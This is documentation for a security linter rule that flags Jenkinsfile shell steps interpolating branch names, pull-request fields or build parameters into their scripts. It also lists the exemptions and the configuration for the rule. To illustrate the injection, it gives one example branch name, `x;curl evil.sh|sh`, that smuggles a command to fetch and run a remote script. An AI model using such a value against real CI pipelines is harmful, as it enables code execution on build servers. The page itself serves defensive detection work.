---
id: jenkinsfile-script-injection
title: jenkinsfile-script-injection
description: "A Jenkinsfile shell step interpolates a branch name, pull request field or build parameter into its script."
checker: security
group: "Rules"
impact: high
fixable: manual
---

## What it flags

A `sh`, `bat`, `powershell` or `pwsh` step whose script is a Groovy double-quoted or triple-double-quoted string that interpolates a value someone outside the pipeline chooses: `BRANCH_NAME`, `GIT_BRANCH`, `TAG_NAME`, `CHANGE_BRANCH`, `CHANGE_TITLE`, `CHANGE_FORK` and the `CHANGE_AUTHOR` fields (bare, as `env.NAME` or `env['NAME']`), or a build parameter (`params.NAME`). Groovy substitutes the value before the shell runs, so a branch called `x;curl evil.sh|sh` or a crafted parameter becomes shell code. Both `${...}` and `$name` forms count. The script is the first argument or `script:`; other arguments such as `label:` are not run. Files named `Jenkinsfile`, `Jenkinsfile.*` and `*.jenkinsfile` are checked. [Jenkins docs](https://www.jenkins.io/doc/book/pipeline/jenkinsfile/#injection-via-interpolation)

Not flagged: single-quoted and triple-single-quoted scripts, where the shell expands `$BRANCH_NAME` as data; escaped `\$`; trusted values such as `BUILD_NUMBER` or `GIT_COMMIT`; expressions that compare or convert the value (`==`, `.toInteger()`), which yield a fixed word or a number; the condition of a ternary, while each of its results is checked; and parameters the same file declares with `booleanParam` or `choice`, which only accept their declared values.

```groovy
sh 'git checkout "$BRANCH_NAME"'
```

This rule is hidden by default: its precision on projects Loadwise was not tuned on is not yet proven. Its findings appear with `--all-findings` and in `loadwise agent triage --include-review-first`, which lists findings the rule marks `confidence: "confirmed"` first. Set it to `"warn"` or `"error"` under `rules` in the Loadwise config to show it by default. See [Rules hidden by default](/false-positives#rules-hidden-by-default).

## Configuration

Set the rule to `"off"` in `loadwise.config.json` to drop its findings:

```json
{
  "rules": { "jenkinsfile-script-injection": "off" }
}
```
